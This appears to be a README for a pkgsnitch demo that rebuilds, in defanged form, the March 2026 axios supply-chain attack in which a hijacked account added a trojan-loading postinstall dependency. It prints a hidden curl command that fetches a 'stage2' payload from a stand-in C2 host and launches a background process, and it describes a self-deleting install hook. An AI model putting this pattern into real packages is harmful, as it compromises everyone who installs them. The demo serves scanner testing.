# Case: axios, March 2026

On 31 March 2026 someone published axios 1.14.1 and 0.30.4 through a hijacked maintainer account. The code of axios was unchanged. The new versions only added one dependency, `plain-crypto-js`, whose install script loaded a remote access trojan. ([post mortem](https://github.com/axios/axios/issues/10636), [GHSA-fw8c-xr5c-95f9](https://github.com/advisories/GHSA-fw8c-xr5c-95f9))

This folder rebuilds the behavior on Linux. It contains none of the original code and is harmless by construction: the script does nothing outside the pkgsnitch sandbox, its host name is under `.invalid` and can never resolve, and nothing that is downloaded would be run.

| Original | Here |
|---|---|
| `axios` 1.14.0 and 1.14.1 | `pkgsnitch-case-http` 1.14.0 and 1.14.1 |
| `plain-crypto-js` 4.2.1, `postinstall: node setup.js` | `pkgsnitch-case-crypto` 4.2.1, the same hook, bundled so that no registry is needed |
| strings hidden as reversed Base64 plus XOR | strings hidden as reversed Base64 |
| loads a Python program with `curl` and starts it in the background | the same command line, but it starts `python3 -c pass` |
| deletes `setup.js`, replaces `package.json` with a clean copy | the same |
| branches for Windows and macOS | left out, the sandbox is Linux |

The strings hidden in `setup.js`:

```
curl -o /tmp/pkgsnitch-case.txt -d product2 -s http://c2.pkgsnitch-case.invalid:8000/stage2 && nohup python3 -c pass > /dev/null 2>&1 &
package.md
package.json
```

Try it:

```
sh demo/axios-2026/pack.sh
pkgsnitch diff --explain pkgsnitch-case-http-1.14.0.tgz pkgsnitch-case-http-1.14.1.tgz
```

pkgsnitch 0.3.0 rated this pair `medium`, which does not fail a check. Since 0.4.0 it is `critical`.
